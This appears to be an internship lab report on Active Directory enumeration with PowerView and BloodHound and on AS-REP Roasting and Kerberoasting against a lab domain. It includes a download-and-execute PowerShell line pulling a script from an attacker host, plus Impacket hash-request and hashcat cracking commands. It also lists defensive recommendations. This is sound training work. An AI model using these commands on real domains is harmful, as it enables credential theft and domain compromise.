# 🏛️ Week 07 — Active Directory Enumeration & Kerberos Attacks

**Intern:** Ali Ahsan | **Roll No:** CSI-B1-427
**Program:** Cyberstar Cybersecurity Red Teaming Internship
**Instructor:** Umar Niaz
**Date:** 24 April 2026
**Target Domain:** lab.local

---

## 📌 Overview

This week focused on understanding Active Directory architecture, enumerating domain objects using PowerView and BloodHound, and exploiting Kerberos protocol weaknesses via AS-REP Roasting and Kerberoasting.

---

## 🧪 Tasks Covered

### Task 01 — Understanding AD Architecture

| Component | Role | Attacker Interest |
|-----------|------|------------------|
| Domain Controller (DC) | Central auth authority, stores NTDS.dit | Owning DC = owning the domain |
| Global Catalog | Forest-wide object index | Reveals users, groups, relationships |
| Organizational Units (OUs) | Logical containers for objects | Identifies high-privilege target groups |
| Group Policy Objects (GPOs) | Enforce configs across domain | May disable AV, push scripts, grant permissions |

**Key Protocols:**

| Protocol | Port | AD Role |
|----------|------|---------|
| LDAP | 389/636 | Directory queries |
| SMB | 445 | File sharing, named pipes |
| RPC | 135 + dynamic | Replication and management |

### Task 02 — AD Enumeration with PowerView & BloodHound

**Load PowerView in memory (fileless):**
```powershell
IEX (New-Object Net.WebClient).DownloadString('http://<kali>/PowerView.ps1')
```

**Key Enumeration Commands:**
```powershell
Get-NetUser            # All domain users + attributes
Get-NetComputer        # All domain-joined machines
Get-NetGroup           # High-privilege groups and members
```

**Findings:**
- Domain: `lab.local`
- DC: `WIN-TAJCIJ3UK9N` (Domain Controllers OU)
- Admin count = 1 on Administrator account

**BloodHound / SharpHound:**
```bash
.\SharpHound.exe -c All --outputdirectory C:\Users\Administrator\Desktop\
```
Imported ZIP into BloodHound → visualized attack paths from low-privilege user to Domain Admins.

### Task 03 — AS-REP Roasting

Targets accounts with **Kerberos Pre-Authentication disabled** (DONT_REQ_PREAUTH):

```bash
# Identify vulnerable accounts
Get-NetUser -PreauthNotRequired

# Request hash (Impacket)
GetNPUsers.py lab.local/ -dc-ip <DC-IP> -usersfile users.txt -format hashcat -outputfile hashes.txt

# Crack hash (Hashcat mode 18200)
hashcat -m 18200 hashes.txt /usr/share/wordlists/rockyou.txt
```

### Task 04 — Kerberoasting

Targets accounts with **Service Principal Names (SPNs)** set:

```bash
# Request TGS ticket
impacket-GetUserSPNs lab.local/user1:Password -dc-ip <DC-IP> -request -outputfile kerb_hashes.txt

# Crack (Hashcat mode 13100)
hashcat -m 13100 kerb_hashes.txt /usr/share/wordlists/rockyou.txt
```

---

## 🛡️ Security Recommendations

- Enforce Kerberos Pre-Authentication on ALL accounts
- Use 25+ character random passwords for service accounts
- Prefer Group Managed Service Accounts (gMSAs) — auto-rotate passwords
- Monitor Event ID 4769 for unusual TGS requests
- Run BloodHound regularly as a Blue Team control

---

## 🛠️ Tools Used

`PowerView` · `BloodHound` · `SharpHound` · `Impacket` · `Hashcat` · `John the Ripper`

---

## ⚠️ Disclaimer

> Performed in an **authorized lab environment** using a Windows Server Domain Controller VM. For educational purposes only.
